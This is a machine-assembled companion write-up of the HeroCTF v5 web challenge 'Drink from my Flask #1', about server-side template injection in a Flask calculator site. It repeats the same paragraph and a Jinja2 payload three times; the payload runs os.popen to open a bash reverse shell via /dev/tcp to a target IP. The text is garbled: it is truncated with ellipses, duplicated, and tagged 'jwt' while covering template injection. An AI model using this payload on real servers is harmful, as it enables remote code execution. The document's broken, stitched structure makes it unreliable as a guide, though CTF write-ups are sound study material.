# Drink from my Flask #1

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2D6A8D30081BDADF`
> Repository: HeroCTF/HeroCTF_v5
> Original path: Web/Drink_from_my_Flask_1/README.md
> Source: https://github.com/HeroCTF/HeroCTF_v5/blob/2c5d2d263493f4c2ddc581f9eb4c5e8ac1ff4af0/Web/Drink_from_my_Flask_1/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `jwt`
**Platform:** HeroCTF V 5
**Difficulty:** 

## Description

A friend of yours got into an argument with a flask developer. He tried handling it himself, but he somehow got his nose broken in the process... Can you put your hacker skills to good use and help him out? You should probably be able to access the server hosting your target's last project, shouldn't you ? I heard is making a lost of programming mistakes... Deploy on deploy.heroctf.fr Format : <REDACTED_FLAG> Author : Log_s

## Concept

A friend of yours got into an argument with a flask developer. He tried handling it himself, but he somehow got his nose broken in the process... Can you put your hacker skills to good use and help him out? You should probably be able to access the server hosting your target's last project, shouldn't you ? I heard is making a lost of programming mistakes... Deploy on deploy.heroctf.fr Format : <REDACTED_FLAG> Author : Log_s

## Objective

Reproduce the documented solution for Drink from my Flask #1 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write up
- Write up (command 2)
- Write up (command 3)

## Tools

netcat, python

## Phases

### analysis: Write up

The landing page looks like this: Trying the calculator with the example from the landing page: If we try to access another page, /admin for example, we get the following error. We now know that only the / and /adminPage routes are available. We could also notice that the /admin route we tried to access is reflected on the page. The challenge's name is pretty obvious and we can guess that the website is running on Flask. Let's try a simple payload and access /{{7*7}}. It looks promising at first

Documented artifact:
Invalid operation

Example: /?op=substract&n1=5&n2=2

**Expected:** Result: 3
...
{{ cycler.__init__.__globals__.os.popen('bash -c \"bash -i >& /dev/tcp/{target_ip}/9999 0>&1\"').read() }}

### analysis: Write up (command 2)

The landing page looks like this: Trying the calculator with the example from the landing page: If we try to access another page, /admin for example, we get the following error. We now know that only the / and /adminPage routes are available. We could also notice that the /admin route we tried to access is reflected on the page. The challenge's name is pretty obvious and we can guess that the website is running on Flask. Let's try a simple payload and access /{{7*7}}. It looks promising at first

```bash
/admin was not found

Only routes / and /adminPage are available
```

**Expected:** Result: 3
...
{{ cycler.__init__.__globals__.os.popen('bash -c \"bash -i >& /dev/tcp/{target_ip}/9999 0>&1\"').read() }}

### analysis: Write up (command 3)

The landing page looks like this: Trying the calculator with the example from the landing page: If we try to access another page, /admin for example, we get the following error. We now know that only the / and /adminPage routes are available. We could also notice that the /admin route we tried to access is reflected on the page. The challenge's name is pretty obvious and we can guess that the website is running on Flask. Let's try a simple payload and access /{{7*7}}. It looks promising at first

```bash
/49 was not found

Only routes / and /adminPage are available
```

**Expected:** Result: 3
...
{{ cycler.__init__.__globals__.os.popen('bash -c \"bash -i >& /dev/tcp/{target_ip}/9999 0>&1\"').read() }}

## Source

- Repository: `HeroCTF/HeroCTF_v5`
- Path: `Web/Drink_from_my_Flask_1/README.md`
- Commit: `2c5d2d263493f4c2ddc581f9eb4c5e8ac1ff4af0`
- URL: https://github.com/HeroCTF/HeroCTF_v5/blob/2c5d2d263493f4c2ddc581f9eb4c5e8ac1ff4af0/Web/Drink_from_my_Flask_1/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
